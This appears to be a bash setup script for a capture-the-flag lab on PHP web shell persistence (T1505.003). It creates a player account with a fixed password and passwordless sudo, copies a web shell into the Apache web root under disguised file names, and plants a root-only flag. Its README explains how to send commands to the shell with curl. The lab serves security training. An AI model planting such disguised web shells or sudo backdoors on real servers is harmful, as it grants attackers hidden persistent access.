#!/bin/bash
# T1505.003 – PHP Web Shell Persistence | Challenge Setup
# Ubuntu 22.04/24.04 | Deps: apache2, php (pre-installed via deps.sh)
set -euo pipefail
PLAYER="player"; PASS="Player@123"
FLAG="HACKTIFY{WEBSHELL_PERSISTENCE_$(hostname|sha256sum|cut -c1-8)}"
id "${PLAYER}" &>/dev/null || { useradd -m -s /bin/bash "${PLAYER}"; echo "${PLAYER}:${PASS}" | chpasswd; }
echo "${PLAYER} ALL=(ALL) NOPASSWD: ALL" > /etc/sudoers.d/player-web
chmod 440 /etc/sudoers.d/player-web

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

# Deploy web shell disguised as an image or config file
cp "${SCRIPT_DIR}/webshell.php" /var/www/html/.config.php
cp "${SCRIPT_DIR}/webshell.php" /var/www/html/images/thumb.php 2>/dev/null || {
    mkdir -p /var/www/html/images
    cp "${SCRIPT_DIR}/webshell.php" /var/www/html/images/thumb.php
}
chmod 644 /var/www/html/.config.php /var/www/html/images/thumb.php

mkdir -p /root/.flags && chmod 700 /root/.flags
echo "${FLAG}" > /root/.flags/flag.txt && chmod 600 /root/.flags/flag.txt

systemctl restart apache2 2>/dev/null || service apache2 restart 2>/dev/null || true

cat > /home/${PLAYER}/README.txt << 'EOF'
=== T1505.003 PHP Web Shell Persistence Challenge ===
Login    : player / Player@123
Scenario : An attacker has planted a web shell on this Apache server.
Goal     : 1. Find the web shell(s) in the document root
           2. Understand how to interact with them
           3. Use the web shell to read /root/.flags/flag.txt
Hints    : Web root is /var/www/html/
           Shell accepts GET param 'k' and POST param 'cmd'
           Use: curl -X POST "http://localhost/.config.php?k=KEY" -d "cmd=COMMAND"
EOF
chown ${PLAYER}:${PLAYER} /home/${PLAYER}/README.txt
echo "[+] T1505.003 PHP Web Shell persistence setup complete."
